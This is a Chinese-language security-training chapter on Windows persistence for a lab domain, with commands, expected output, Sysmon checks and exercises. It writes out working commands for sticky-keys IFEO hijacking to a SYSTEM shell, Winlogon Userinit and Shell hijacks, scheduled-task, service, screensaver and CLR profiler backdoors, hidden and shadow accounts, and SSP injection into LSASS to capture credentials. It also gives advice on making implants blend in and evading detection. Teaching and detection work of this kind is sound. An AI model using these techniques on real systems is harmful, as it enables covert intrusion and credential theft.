持久化
========================================

本节导学
----------------------------------------

学完本节，你能在一台已获得管理员权限的 Windows 主机上列出六类以上可落地的持久化位置，并对每一类给出"写入命令 + 验证命令 + 应看到的输出"。前置知识是 ``windows/info`` 的账户与服务枚举、``windows/privilege`` 的令牌与完整性级别。真实工作中，持久化比拼的不是能否植入，而是植入物能否和系统原生条目混在一起，不被单独挑出来。

原理
----------------------------------------

持久化是"让代码在我停止交互之后仍会被执行"的一类技术的统称，本质是把执行权挂到系统必然会触发的机制上。

生活化类比：写字楼里每个员工只有自家门禁，但物业、消防、保洁持有万能钥匙，并且他们在固定时间必然出现。攻击者真正做的是把自己的程序塞进物业的工单，而不是去配一把新钥匙，系统会按既有流程替他把门打开。

因果链是：Windows 为了可用性内置了大量自启动、自动执行、自动加载的机制，这些机制的设计前提是"配置它的人是可信的"。只要配置文件本身对低权限用户可写，机制就会在下次触发时执行被篡改的内容。所以持久化问题的根在**可写性**，不在权限提升。

分类与判断
----------------------------------------

按载体分：注册表键值、文件系统目录、服务与计划任务、账户与认证组件（SSP、CLR、Winlogon）。判据是"是否存在一个系统会自动读取的配置点"。

按触发时机分：开机（自启服务、RunServices）、用户登录（Userinit、登录脚本、启动目录）、定时（计划任务、at）、事件触发（IFEO、屏幕保护、CLR 加载）。判据是"目标主机多久会经历一次这种事件"。

按权限要求分：用户级（HKCU 与用户启动目录，只影响该用户）、管理员级（HKLM、服务、系统计划任务）、SYSTEM 级（必须先拿到 SYSTEM 才能写）。判据是"当前令牌写这个键值会不会被拒绝"。

按隐蔽性分：可见（Run 键、启动目录，任何管理员用 autoruns 一眼看到）、半隐藏（ADS、设备保留字、``$`` 结尾账户）、隐蔽（IFEO、SSP、CLR、Winlogon Notify）。判据是"常规枚举工具默认会不会列出来"。

前置知识速查
----------------------------------------

- 读写注册表：``reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Run"`` 查看，``reg add`` 配合 ``/v /t /d /f`` 写入。
- 计划任务：``schtasks /create /tn TASK_NAME /sc onlogon /tr "cmd.exe /c calc.exe"``。
- 文件属性与数据流：``attrib +s +h FILE`` 设系统隐藏属性，``dir /r`` 显示附加数据流。
- 账户操作：``net user USER PASS /add`` 建用户，``net localgroup Administrators USER /add`` 提组。
- 自启动总览：``autorunsc64.exe -a * -s -h -m`` 一次列出全部自启动点及签名状态。

环境准备
----------------------------------------

- 靶场：Windows 10 虚拟机作受害机，Windows Server 2019 作域控，自建实验域 ``DOMAIN.LOCAL``，域控地址记作 ``DC_IP``。
- 账户：受害机准备本地管理员 ``USER`` 与密码 ``PASS``，另建普通用户 ``LOW`` 用于对照"哪些位置写不进去"。
- 观测：安装 Sysmon 并加载默认规则，后续每一步写入都应能在事件 11（文件创建）、13（注册表写入）、1（进程创建）里找到对应记录。
- 回滚：动注册表前先备份，``reg export "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" winlogon.bak.reg``。

分步实操
----------------------------------------

第一步：隐藏文件与备用数据流
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

先做最基础的一层，确认文件能被藏起来但仍可被系统执行。

::

    attrib +s +a +r +h C:\ProgramData\payload.exe
    type C:\ProgramData\payload.exe > C:\ProgramData\readme.txt:payload.exe
    dir /r C:\ProgramData\readme.txt

应看到：``dir /a`` 才能列出被改属性的文件；``dir /r`` 在 readme.txt 下列出 ``readme.txt:payload.exe:$DATA`` 这一段流名。``aux``、``prn``、``con``、``nul`` 以及 ``com1`` 到 ``com9``、``lpt1`` 到 ``lpt9`` 是 DOS 时代的设备保留字，以这类名字创建的路径在部分工具里处理异常。

判读：ADS 里的内容用普通 ``dir`` 和资源管理器都看不到，但用 ``more`` 或 PowerShell 的 ``Get-Content -Stream`` 能读出来，说明它只是"不显示"而非加密，属于低强度隐蔽。

第二步：映像劫持
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

高版本 Windows 里直接替换系统文件会触发文件保护，改用调试器重定向。

::

    reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe" /v Debugger /t REG_SZ /d "C:\Windows\System32\cmd.exe" /f

应看到：登录界面或锁屏界面连按五次 Shift 弹出 cmd，而不是粘滞键对话框。``sethc.exe`` 是系统在五次 Shift 时调用的粘滞键处理程序，它运行在 Winlogon 桌面上、以 SYSTEM 身份启动。

判读：IFEO 的作用是"程序启动前先启动 Debugger 指定的程序"，因此不必替换 sethc.exe 本体就完成了替换效果。拿到的是 SYSTEM shell，且这一步不需要向磁盘写任何可执行文件。

第三步：计划任务
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

::

    schtasks /create /tn "TEST_OnLogon" /sc onlogon /tr "cmd.exe /c calc.exe" /f
    schtasks /create /tn "TEST_OnStartup" /sc onstart /ru system /tr "cmd.exe /c calc.exe" /f
    schtasks /query /tn "TEST_OnLogon" /fo LIST /v

应看到：``/query /v`` 输出中 ``Run As User`` 与 ``Task To Run`` 两行，值分别是触发账户和命令行。``onlogon`` 任意用户登录即触发，``onstart`` 需要重启才触发且可指定以 system 运行。

判读：Windows 有 ``schtasks`` 与 ``at`` 两套机制，``at`` 在较高版本已经弃用，只在老系统上可用。计划任务能指定任意账户、能重复触发，是最"合法"的持久化形态，也因此最常出现在基线比对结果里。

第四步：登录脚本与 Winlogon Helper
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

Winlogon 负责登录、注销、加载用户配置文件、锁定屏幕等流程，它从这个注册表分支决定登录期间启动哪些进程。

::

    reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v Userinit /t REG_SZ /d "C:\Windows\System32\userinit.exe,C:\ProgramData\payload.exe," /f
    reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v Shell /t REG_SZ /d "explorer.exe,C:\ProgramData\payload.exe" /f
    reg add "HKCU\Environment" /v UserInitMprLogonScript /t REG_SZ /d "C:\ProgramData\payload.exe" /f

应看到：``Userinit`` 的原始值本身就带结尾逗号，因为该键允许用逗号分隔多个程序；``Shell`` 正常只有 explorer.exe。

判读：HKLM 下两处影响所有用户、在登录早期以高权限执行；``HKCU\Environment`` 下的 ``UserInitMprLogonScript`` 只影响当前用户，且普通用户就能写，是最常被漏掉的一条。``Notify`` 子键用于加载 DLL，形态与 Shell、Userinit 不同，检测规则也要分开写。

第五步：Run 系列与启动目录
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

::

    reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Run"
    reg query "HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer\Run"
    dir "C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp"

应看到：每台机器上 ``Run`` 键本来就有五到十几条正常条目，新增一条并不会显得突兀。

判读：``Run`` 与 ``RunOnce`` 的区别只在于后者执行一次后自动删除，``RunOnceEx`` 是它的变体；``Policies\Explorer\Run`` 由策略写入，常规工具常漏；``RunServices`` 与 ``RunServicesOnce`` 是老的服务启动项键位，现代系统仍可被读取；启动目录有两份，``ProgramData`` 下那份对所有用户生效，``%APPDATA%`` 下那份只对本人生效。NT6 之前这两条路径为 ``C:\Documents and Settings\Username\Start Menu\Programs\StartUp`` 与 All Users 下的同名目录。

第六步：服务、屏幕保护与 CLR
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

::

    sc create TEST_SVC binPath= "cmd.exe /c C:\ProgramData\payload.exe" start= auto
    sc qc TEST_SVC
    reg add "HKCU\Control Panel\Desktop" /v SCRNSAVE.EXE /t REG_SZ /d "C:\ProgramData\payload.scr" /f
    reg add "HKCU\Control Panel\Desktop" /v ScreenSaveTimeOut /t REG_SZ /d 60 /f

应看到：``sc qc`` 显示 ``START_TYPE`` 为 ``AUTO_START``、``SERVICE_START_NAME`` 为 ``LocalSystem``；屏保键齐备后，空闲一分钟系统就会加载 ``.scr`` 文件。

判读：``.scr`` 本质是 PE 文件，由系统按屏保设置主动加载，属于"用户不操作也会执行"的一类，配套键还有 ``ScreenSaveActive`` 与 ``ScreenSaverIsSecure``。CLR 是公共语言运行时，可以粗略理解为 .NET 虚拟机，.NET 程序离不开它，因此劫持 CLR 也能形成后门：设置 ``COR_ENABLE_PROFILING=1`` 与 ``COR_PROFILER={CLSID}`` 后，加载该运行时的进程会顺带加载指定的 profiler DLL。这几类的共性都是"改一个系统会主动读取的配置"，检测视角见 ``windows/evasion``。

第七步：账户与认证组件
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

::

    net user hacker$ PASS /add
    reg query "HKLM\SAM\SAM\Domains\Account\Users" /s
    reg add "HKLM\SYSTEM\CurrentControlSet\Control\Lsa" /v SecurityPackages /t REG_MULTI_SZ /d "pkg1\0pkg2" /f

应看到：用户名以 ``$`` 结尾时，``net user`` 的列表里看不到它，但控制面板的用户账户页仍可能列出；``reg query /s`` 能把每个 RID 子项连同 ``F`` 值等二进制字段一并展开。

判读：``$`` 结尾只影响一部分列表显示，不是真正的隐藏。修改 ``F`` 值里的账户标志字节并导回，可以做出只在注册表里存在的影子账户。SSP 注入则是改 ``Lsa`` 下的安全包列表、把 DLL 放进 System32，重启后由 LSASS 加载，可记录后续的认证材料。账户类最容易被"本地账户与域账户比对"发现，改 Lsa 会触发 LSASS 加载非微软模块的高价值告警。

验证与判读
----------------------------------------

- 成功判据：重启或重新登录后目标进程出现在 ``Get-Process`` 中，且父进程符合预期（sethc 劫持的父进程是 winlogon）。
- 失败先查三件事：触发条件是否真的发生过；写入的键值是否被组策略或安全软件回滚；执行账户是否有权读取 payload。
- 自查用 ``autorunsc64.exe -a * -s -h -m`` 加 ``Get-ScheduledTask``，如果自己的工具都列不出来，说明落在了覆盖盲区，要人工核对注册表。
- Sysmon 复核：应有事件 1（进程创建）与 13（注册表写入），两者时间戳相差应在毫秒级。

常见坑
----------------------------------------

- IFEO 写成功但按 Shift 无反应：现象是没弹出 cmd，原因是 Debugger 路径含空格未加引号。
- 改 Userinit 后登录黑屏：现象是只剩壁纸，原因是末尾逗号丢了或路径写错，userinit 之后无法继续加载 shell。
- 计划任务报"拒绝访问"：现象是 schtasks 返回错误码，原因是 ``/ru system`` 需要管理员令牌。
- 屏保后门不触发：现象是空闲后毫无动作，原因是 ``ScreenSaveActive`` 为 0 或没设 ``ScreenSaveTimeOut``。

练习
----------------------------------------

1. 用 ``autorunsc64.exe -a * -s -h -m`` 导出一台干净机器的自启动清单，做完第一步后重新导出，diff 出新增项。
2. 用计划任务做一次 onlogon 持久化，要求任务名与系统自带任务风格一致，并说明这样做的目的。
3. 复现 IFEO 劫持 sethc，再分别用 ``reg query`` 与 Sysmon 日志各写一条检测规则。
4. 综合题：在开启 Defender 与 Sysmon 的机器上完成一次持久化，要求除事件 1 外不产生其它可疑记录，并说明为什么这条路无法完全消除痕迹。

小结
----------------------------------------

原理是把执行权挂到系统必然触发的机制上，判据是"该配置点可写且会被自动读取"，动作是先枚举自启动面、再挑与原生条目最相似的一条落地并逐条验证。

参考链接
----------------------------------------

- `MITRE ATT&CK TA0003 Persistence <https://attack.mitre.org/tactics/TA0003/>`_
- `MITRE ATT&CK T1547 Boot or Logon Autostart Execution <https://attack.mitre.org/techniques/T1547/>`_
- `Autoruns for Windows <https://learn.microsoft.com/en-us/sysinternals/downloads/autoruns>`_
- `Sysmon <https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon>`_